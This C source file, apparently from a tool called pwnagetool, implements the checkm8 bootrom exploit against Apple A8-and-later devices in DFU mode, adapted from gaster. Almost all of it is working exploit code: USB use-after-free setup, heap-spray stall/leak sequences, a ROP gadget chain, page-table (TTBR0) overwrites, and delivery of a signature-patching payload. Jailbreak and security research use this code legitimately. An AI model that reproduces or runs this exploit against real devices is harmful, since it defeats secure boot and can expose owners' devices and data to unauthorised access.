/* Copyright 2023 0x7ff
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 * http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 *
 * Modified for pwnagetool.
 */
/* A8+ checkm8 engine, from gaster (0x7ff), parameterized by the config table. */
#include "checkm8_a8.h"
#include "dfu.h"
#include "exec.h"
#include "util.h"
#include <inttypes.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#define ARM_16K_TT_L2_SZ              (0x2000000U)
#define DFU_FILE_SUFFIX_LEN           (16)
#define EP0_MAX_PACKET_SZ             (0x40)
#define USB_MAX_STRING_DESCRIPTOR_IDX (10)
#define MAX_BLOCK_SZ                  (0x50)

/* gaster retries each groom step unbounded; we bound by wall-clock, not a try count:
 * AMD/VIA controllers need a partial that is ~1000x rarer than on Intel/Apple, and
 * elapsed time is controller-speed independent where a try count is not. */
#define CHECKM8_DEFAULT_BUDGET_MS 5000

static uint64_t
checkm8_deadline(void) {
	return mono_nanos() + (uint64_t)env_u("PWNAGE_CHECKM8_BUDGET_MS", CHECKM8_DEFAULT_BUDGET_MS) * 1000000ULL;
}

typedef struct {
	uint64_t func, arg;
} callback_t;

typedef struct {
	uint32_t endpoint, pad_0;
	uint64_t io_buffer;
	uint32_t status, io_len, ret_cnt, pad_1;
	uint64_t callback, next;
} dfu_callback_t;

/* Shared head of payload_A9's and payload_notA9's trailing constants. */
typedef struct {
	uint64_t pwnd[2], payload_dest, dfu_handle_bus_reset, dfu_handle_request, payload_off, payload_sz, memcpy_addr,
	         gUSBSerialNumber, usb_create_string_descriptor, usb_serial_number_string_descriptor;
} payload_hdr_t;

#include "payloads/payload_A9.h"
#include "payloads/payload_notA9.h"
#include "payloads/payload_handle_checkm8_request.h"

/* payload_handle_checkm8_request's trailing constants. */
#define HANDLER_NCONSTS 12

static const char *pwnd_str = " PWND:[checkm8]";

static unsigned
next_abort_timeout(unsigned t) {
	return (t + 1) % (usb_timeout - usb_abort_timeout_min + 1) + usb_abort_timeout_min;
}

static bool
checkm8_stage_reset(const usb_handle_t *handle, const device_config_t *cfg) {
	(void)cfg;
	if(usb_xfer(handle, DFU_REQ_OUT, DFU_DNLOAD, 0, 0, NULL, DFU_FILE_SUFFIX_LEN) == DFU_FILE_SUFFIX_LEN &&
	   dfu_set_state_wait_reset(handle) &&
	   usb_xfer(handle, DFU_REQ_OUT, DFU_DNLOAD, 0, 0, NULL, EP0_MAX_PACKET_SZ) == EP0_MAX_PACKET_SZ) {
		return true;
	}
	usb_xfer(handle, DFU_REQ_OUT, DFU_CLR_STATUS, 0, 0, NULL, 0);
	return false;
}

static bool
checkm8_stage_setup(const usb_handle_t *handle, const device_config_t *cfg) {
	size_t pad = cfg->cm8.config_overwrite_pad;
	unsigned abort_timeout = usb_timeout - 1;
	uint64_t deadline = checkm8_deadline();
	int sent;

	do {
		if((sent = usb_xfer_async(handle, DFU_REQ_OUT, DFU_DNLOAD, 0, 0, NULL, DFU_MAX_TRANSFER_SZ, abort_timeout)) >= 0 &&
		   (size_t)sent < pad && usb_xfer(handle, 0, 0, 0, 0, NULL, (uint16_t)(pad - (size_t)sent)) == LIBUSB_ERROR_PIPE) {
			return true;
		}
		usb_xfer(handle, DFU_REQ_OUT, DFU_DNLOAD, 0, 0, NULL, EP0_MAX_PACKET_SZ);
		abort_timeout = next_abort_timeout(abort_timeout);
	} while(mono_nanos() < deadline);
	fputs("ERROR: UaF setup did not land within the time budget.\n", stderr);
	return false;
}

/* gaster's leak: the real serial string under a bogus langid, not usb_req_leak's 0x304/0x40A. */
static int
checkm8_leak_req(const usb_handle_t *handle, uint16_t len, unsigned abort_ms) {
	return usb_xfer_async(handle, LIBUSB_ENDPOINT_IN, LIBUSB_REQUEST_GET_DESCRIPTOR, (LIBUSB_DT_STRING << 8) | handle->serial_idx, USB_MAX_STRING_DESCRIPTOR_IDX, NULL, len, abort_ms);
}

static bool
checkm8_usb_request_leak(const usb_handle_t *handle) {
	return checkm8_leak_req(handle, EP0_MAX_PACKET_SZ, 1) == 0;
}

static bool
checkm8_stall(const usb_handle_t *handle) {
	unsigned abort_timeout = usb_timeout - 1;
	uint64_t deadline = checkm8_deadline();
	int sent;

	do {
		if((sent = checkm8_leak_req(handle, 3 * EP0_MAX_PACKET_SZ, abort_timeout)) >= 0 && sent < 3 * EP0_MAX_PACKET_SZ && checkm8_usb_request_leak(handle)) {
			return true;
		}
		abort_timeout = next_abort_timeout(abort_timeout);
	} while(mono_nanos() < deadline);
	return false;
}

static bool
checkm8_no_leak(const usb_handle_t *handle) {
	return checkm8_leak_req(handle, 3 * EP0_MAX_PACKET_SZ + 1, 1) == 0;
}

static bool
checkm8_usb_request_stall(const usb_handle_t *handle) {
	return usb_xfer(handle, LIBUSB_RECIPIENT_ENDPOINT, LIBUSB_REQUEST_SET_FEATURE, 0, 0x80, NULL, 0) == LIBUSB_ERROR_PIPE;
}

static bool
checkm8_stall_leak_no_leak(const usb_handle_t *handle) {
	return checkm8_usb_request_stall(handle) && checkm8_usb_request_leak(handle) && checkm8_no_leak(handle);
}

static bool
checkm8_leak_no_leak(const usb_handle_t *handle) {
	return checkm8_usb_request_leak(handle) && checkm8_no_leak(handle);
}

static bool
checkm8_retry(const usb_handle_t *handle, bool (*step)(const usb_handle_t *), const char *what) {
	uint64_t deadline = checkm8_deadline();

	do {
		if(step(handle)) {
			return true;
		}
	} while(mono_nanos() < deadline);
	fprintf(stderr, "ERROR: heap spray step '%s' did not land within the time budget.\n", what);
	return false;
}

static bool
checkm8_stage_spray(const usb_handle_t *handle, const device_config_t *cfg) {
	const checkm8_offsets_t *o = &cfg->cm8;
	size_t i;

	/* A8/A9 have no hole to punch: one stall+leak+no_leak per try. */
	if(o->config_hole == 0) {
		if(!checkm8_retry(handle, checkm8_stall_leak_no_leak, "stall+leak+no_leak")) {
			return false;
		}
	} else {
		if(!checkm8_stall(handle)) {
			fputs("ERROR: heap spray stall did not land within the time budget.\n", stderr);
			return false;
		}
		for(i = 0; i < o->config_hole; ++i) {
			if(!checkm8_retry(handle, checkm8_no_leak, "no_leak")) {
				return false;
			}
		}
		if(!checkm8_retry(handle, checkm8_leak_no_leak, "leak+no_leak")) {
			return false;
		}
	}
	usb_xfer(handle, DFU_REQ_OUT, DFU_CLR_STATUS, 0, 0, NULL, 3 * EP0_MAX_PACKET_SZ + 1);
	return true;
}

static size_t
usb_rop_callbacks(uint8_t *buf, uint64_t addr, uint64_t func_gadget, const callback_t *callbacks, size_t callback_cnt) {
	uint8_t block_0[MAX_BLOCK_SZ], block_1[MAX_BLOCK_SZ];
	size_t i, j, sz = 0, block_0_sz, block_1_sz;

	for(i = 0; i < callback_cnt; i += 5) {
		block_1_sz = block_0_sz = 0;
		for(j = 0; j < 5; ++j) {
			addr += MAX_BLOCK_SZ / 5;
			if(j == 4) {
				addr += MAX_BLOCK_SZ;
			}
			if(i + j < callback_cnt) {
				put_le(block_0 + block_0_sz, func_gadget, 8);
				put_le(block_0 + block_0_sz + 8, i + j < callback_cnt - 1 ? addr : 0, 8);
				put_le(block_1 + block_1_sz, callbacks[i + j].arg, 8);
				put_le(block_1 + block_1_sz + 8, callbacks[i + j].func, 8);
				block_1_sz += 16;
			} else {
				put_le(block_0 + block_0_sz, 0, 8);
				put_le(block_0 + block_0_sz + 8, 0, 8);
			}
			block_0_sz += 16;
		}
		memcpy(buf + sz, block_0, block_0_sz);
		sz += block_0_sz;
		memcpy(buf + sz, block_1, block_1_sz);
		sz += block_1_sz;
	}
	return sz;
}

static bool
checkm8_stage_patch(const usb_handle_t *handle, const device_config_t *cfg) {
	const checkm8_offsets_t *o = &cfg->cm8;
	const uint64_t handler_consts[HANDLER_NCONSTS] = {
		o->handle_interface_request, o->insecure_memory_base, MAGIC64(EXEC_MAGIC), MAGIC64(DONE_MAGIC),
		MAGIC64(MEMC_MAGIC), o->memcpy_addr, o->usb_core_do_transfer, o->dfu_total_received, o->dfu_status,
		o->dfu_state, o->dfu_handle_request, o->dfu_bus_reset_fn
	};
	const callback_t callbacks[] = {
		{ o->write_ttbr0, o->insecure_memory_base },
		{ o->tlbi, 0 },
		{ o->insecure_memory_base + ARM_16K_TT_L2_SZ + o->ttbr0_sram_off + 2 * sizeof(uint64_t), 0 },
		{ o->write_ttbr0, o->ttbr0_addr },
		{ o->tlbi, 0 },
		{ o->ret_gadget, 0 }
	};
	bool a9 = (cfg->chip_flags & CHIP_A9_PAYLOAD) != 0;
	bool l2_alias = (cfg->chip_flags & CHIP_L2_ALIAS) != 0;
	bool one_xfer = (cfg->chip_flags & CHIP_ONE_TRANSFER) != 0;
	/* The payloads write sigpatch64 through the same writable VROM alias. */
	uint64_t patch_alias = !a9 && l2_alias ? ARM_16K_TT_L2_SZ : 0;
	size_t hdr_sz = sizeof(payload_hdr_t) + (a9 ? 3 : 2) * sizeof(uint64_t);
	size_t payload_sz = a9 ? payload_A9_bin_len : payload_notA9_bin_len;
	size_t handler_sz = payload_handle_checkm8_request_bin_len - sizeof(handler_consts);
	size_t sigtbl_sz = 16 * (size_t)o->nsigpatch64;
	size_t i, data_sz = 0, packet_sz, rop_end = 0, payload_start, handler_off;
	dfu_callback_t overwrite;
	payload_hdr_t hdr;
	uint8_t *data;

	if(payload_sz <= hdr_sz || payload_handle_checkm8_request_bin_len <= sizeof(handler_consts)) {
		return false;
	}
	payload_sz -= hdr_sz;
	if((data = calloc(1, (l2_alias ? DFU_MAX_TRANSFER_SZ : 0) + payload_sz + hdr_sz + sigtbl_sz + handler_sz + sizeof(handler_consts))) == NULL) {
		return false;
	}
	if(l2_alias) {
		put_le(data + o->ttbr0_vrom_off, 0x1000006A5, 8);
		put_le(data + o->ttbr0_vrom_off + 8, 0x60000100000625, 8);
		put_le(data + o->ttbr0_sram_off, 0x60000180000625, 8);
		put_le(data + o->ttbr0_sram_off + 8, 0x1800006A5, 8);
		rop_end = offsetof(dfu_callback_t, callback) + usb_rop_callbacks(data + offsetof(dfu_callback_t, callback), o->insecure_memory_base, o->func_gadget, callbacks, sizeof(callbacks) / sizeof(callbacks[0]));
		data_sz = o->ttbr0_sram_off + 16;
	}
	payload_start = data_sz;
	if(one_xfer) {
		handler_off = o->ttbr0_vrom_off + 16;
		if(handler_off < rop_end || handler_off + handler_sz + sizeof(handler_consts) > o->ttbr0_sram_off ||
		   payload_start + payload_sz + hdr_sz + sigtbl_sz > DFU_MAX_TRANSFER_SZ) {
			fputs("ERROR: checkm8 payload does not fit in one DFU transfer.\n", stderr);
			free(data);
			return false;
		}
	} else {
		handler_off = payload_start + payload_sz + hdr_sz + sigtbl_sz;
	}
	memcpy(data + data_sz, a9 ? payload_A9_bin : payload_notA9_bin, payload_sz);
	data_sz += payload_sz;

	memset(&hdr, 0, sizeof(hdr));
	memcpy(hdr.pwnd, pwnd_str, strlen(pwnd_str));
	hdr.payload_dest = o->boot_tramp_end - handler_sz - sizeof(handler_consts);
	hdr.dfu_handle_bus_reset = o->dfu_handle_bus_reset;
	hdr.dfu_handle_request = o->dfu_handle_request;
	hdr.payload_off = handler_off - payload_start;
	hdr.payload_sz = handler_sz + sizeof(handler_consts);
	hdr.memcpy_addr = o->memcpy_addr;
	hdr.gUSBSerialNumber = o->gUSBSerialNumber;
	hdr.usb_create_string_descriptor = o->usb_create_string_descriptor;
	hdr.usb_serial_number_string_descriptor = o->usb_serial_number_string_descriptor;
	memcpy(data + data_sz, &hdr, sizeof(hdr));
	data_sz += sizeof(hdr);
	if(a9) {
		put_le(data + data_sz, o->ttbr0_addr + o->ttbr0_vrom_off, 8);
		data_sz += 8;
	}
	put_le(data + data_sz, o->patch_addr + patch_alias, 8);
	put_le(data + data_sz + 8, o->nsigpatch64, 8);
	data_sz += 16;
	/* The (addr, value) sigpatch64 table the payload's patch loop walks. */
	for(i = 0; i < o->nsigpatch64; ++i) {
		put_le(data + data_sz, o->sigpatch64[i].addr + patch_alias, 8);
		put_le(data + data_sz + 8, o->sigpatch64[i].val, 8);
		data_sz += 16;
	}
	memcpy(data + handler_off, payload_handle_checkm8_request_bin, handler_sz);
	memcpy(data + handler_off + handler_sz, handler_consts, sizeof(handler_consts));
	if(!one_xfer) {
		data_sz = handler_off + handler_sz + sizeof(handler_consts);
	}

	memset(&overwrite, 0, sizeof(overwrite));
	if(!l2_alias) {
		overwrite.callback = o->insecure_memory_base;
	} else if(checkm8_usb_request_stall(handle) && checkm8_usb_request_leak(handle)) {
		overwrite.callback = o->nop_gadget;
		overwrite.next = o->insecure_memory_base;
	} else {
		free(data);
		return false;
	}
	if(usb_xfer(handle, LIBUSB_RECIPIENT_ENDPOINT, LIBUSB_REQUEST_SET_FEATURE, 0, 0x80, &overwrite, sizeof(overwrite)) != LIBUSB_ERROR_PIPE) {
		free(data);
		return false;
	}
	/* Unlike dfu_send, gaster sends every packet whatever the previous one returned. */
	for(i = 0; i < data_sz; i += packet_sz) {
		packet_sz = MIN(data_sz - i, DFU_MAX_TRANSFER_SZ);
		usb_xfer(handle, DFU_REQ_OUT, DFU_DNLOAD, 0, 0, &data[i], (uint16_t)packet_sz);
	}
	if(!one_xfer) {
		usb_xfer(handle, DFU_REQ_OUT, DFU_DNLOAD, 0, 0, NULL, DFU_FILE_SUFFIX_LEN);
		usb_xfer(handle, DFU_REQ_OUT, DFU_DNLOAD, 0, 0, NULL, 0);
	}
	dfu_check_status(handle, DFU_STATUS_OK, DFU_STATE_MANIFEST_SYNC);
	dfu_check_status(handle, DFU_STATUS_OK, DFU_STATE_MANIFEST);
	dfu_check_status(handle, DFU_STATUS_OK, DFU_STATE_MANIFEST_WAIT_RESET);
	free(data);
	return true;
}

uint64_t
checkm8_a8_handler_addr(const device_config_t *cfg) {
	return cfg->cm8.boot_tramp_end - payload_handle_checkm8_request_bin_len;
}

bool
checkm8_a8_pwn(usb_handle_t *handle, const device_config_t *cfg) {
	static const struct {
		const char *name;
		bool (*run)(const usb_handle_t *, const device_config_t *);
	} stages[] = {
		{ "reset", checkm8_stage_reset },
		{ "setup", checkm8_stage_setup },
		{ "spray", checkm8_stage_spray },
		{ "patch", checkm8_stage_patch },
	};
	size_t stage = 0;

	puts("*** checkm8 exploit by axi0mX ***");
	DBG("checkm8: gaster flow\n");
	usb_handle_init(handle);
	/* One pass through the stages: a failed stage, or no PWND after the patch,
	 * is a failure rather than a silent rerun of the whole exploit. */
	while(usb_acquire(handle, USB_ACQUIRE_TIMEOUT)) {
		if(handle->cpid != cfg->cpid) {
			fprintf(stderr, "ERROR: device is not the checkm8 DFU device being pwned (serial \"%s\").\n", handle->serial);
			usb_release(handle);
			return false;
		}
		if(handle->pwned || stage == sizeof(stages) / sizeof(stages[0])) {
			usb_release(handle);
			return handle->pwned;
		}
		DBG("checkm8: %s\n", stages[stage].name);
		if(!stages[stage].run(handle, cfg)) {
			fprintf(stderr, "ERROR: checkm8 %s stage failed, re-enter DFU and retry.\n", stages[stage].name);
			usb_release(handle);
			return false;
		}
		++stage;
		usb_reset(handle);
		usb_release(handle);
	}
	fputs("ERROR: device did not come back after a USB reset.\n", stderr);
	return false;
}
